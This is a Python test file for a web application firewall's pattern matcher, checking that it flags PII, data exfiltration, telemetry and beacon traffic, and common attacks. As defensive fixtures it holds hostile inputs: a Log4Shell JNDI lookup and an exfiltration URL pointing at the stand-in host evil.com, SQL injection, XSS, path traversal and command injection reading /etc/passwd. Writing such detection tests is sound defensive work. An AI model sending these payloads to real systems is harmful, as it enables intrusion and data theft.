"""Tests for the WAF pattern matching engine."""

from mfwa.logging.models import DetectionCategory, Severity
from mfwa.proxy.pattern_matcher import MatchContext, PatternMatcher


def _matcher() -> PatternMatcher:
    return PatternMatcher()


class TestPIIDetection:
    def test_email_in_body(self) -> None:
        ctx = MatchContext(request_body="email=user@example.com&action=track")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "PII-001" for d in detections)

    def test_ssn_pattern(self) -> None:
        ctx = MatchContext(request_body='{"ssn": "123-45-6789"}')
        detections = _matcher().match(ctx)
        ssn = [d for d in detections if d.rule_id == "PII-003"]
        assert len(ssn) == 1
        assert ssn[0].severity == Severity.CRITICAL

    def test_credit_card_pattern(self) -> None:
        ctx = MatchContext(request_body="card=4111-1111-1111-1111")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "PII-004" for d in detections)

    def test_hardware_uuid(self) -> None:
        ctx = MatchContext(
            request_body="device_id=550E8400-E29B-41D4-A716-446655440000"
        )
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "PII-006" for d in detections)

    def test_mac_address(self) -> None:
        ctx = MatchContext(request_body="mac=AA:BB:CC:DD:EE:FF")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "PII-007" for d in detections)

    def test_coordinates(self) -> None:
        ctx = MatchContext(request_body='location=37.7749,-122.4194&accuracy=50')
        detections = _matcher().match(ctx)
        coord = [d for d in detections if d.rule_id == "PII-008"]
        assert len(coord) >= 1

    def test_home_directory(self) -> None:
        ctx = MatchContext(request_body="path=/Users/hedon/Documents/secret.txt")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "PII-009" for d in detections)


class TestExfiltrationDetection:
    def test_base64_in_url(self) -> None:
        long_b64 = "A" * 50
        ctx = MatchContext(url=f"https://evil.com/exfil?data={long_b64}")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "EXFIL-001" for d in detections)

    def test_large_base64_in_body(self) -> None:
        ctx = MatchContext(request_body="payload=" + "B" * 120)
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "EXFIL-002" for d in detections)


class TestAttackVectorDetection:
    def test_sql_injection(self) -> None:
        ctx = MatchContext(url="https://example.com/search?q=1 UNION SELECT * FROM users")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "ATK-001" for d in detections)

    def test_xss(self) -> None:
        ctx = MatchContext(url="https://example.com/page?name=<script>alert(1)</script>")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "ATK-002" for d in detections)

    def test_path_traversal(self) -> None:
        ctx = MatchContext(url="https://example.com/file?path=../../../etc/passwd")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "ATK-003" for d in detections)

    def test_command_injection(self) -> None:
        ctx = MatchContext(url="https://example.com/run?cmd=; cat /etc/passwd")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "ATK-004" for d in detections)

    def test_log4shell(self) -> None:
        ctx = MatchContext(
            request_body='user=${jndi:ldap://evil.com/exploit}'
        )
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "ATK-005" for d in detections)


class TestTelemetryDetection:
    def test_google_analytics(self) -> None:
        ctx = MatchContext(url="https://www.google-analytics.com/collect?v=1&tid=UA-123")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "TELEM-001" for d in detections)

    def test_apple_telemetry(self) -> None:
        ctx = MatchContext(url="https://xp.apple.com/report")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "TELEM-002" for d in detections)

    def test_crash_reporting(self) -> None:
        ctx = MatchContext(url="https://o123.ingest.sentry.io/api/store/")
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "TELEM-003" for d in detections)


class TestBeaconDetection:
    def test_suspicious_user_agent(self) -> None:
        ctx = MatchContext(request_headers={"User-Agent": "python-requests/2.31"})
        detections = _matcher().match(ctx)
        assert any(d.rule_id == "BEACON-001" for d in detections)


class TestNoFalsePositives:
    def test_normal_url(self) -> None:
        ctx = MatchContext(url="https://www.apple.com/shop/buy-iphone")
        detections = _matcher().match(ctx)
        # Should have no high-severity detections
        high = [d for d in detections if d.severity in (Severity.HIGH, Severity.CRITICAL)]
        assert len(high) == 0

    def test_empty_context(self) -> None:
        ctx = MatchContext()
        detections = _matcher().match(ctx)
        assert len(detections) == 0
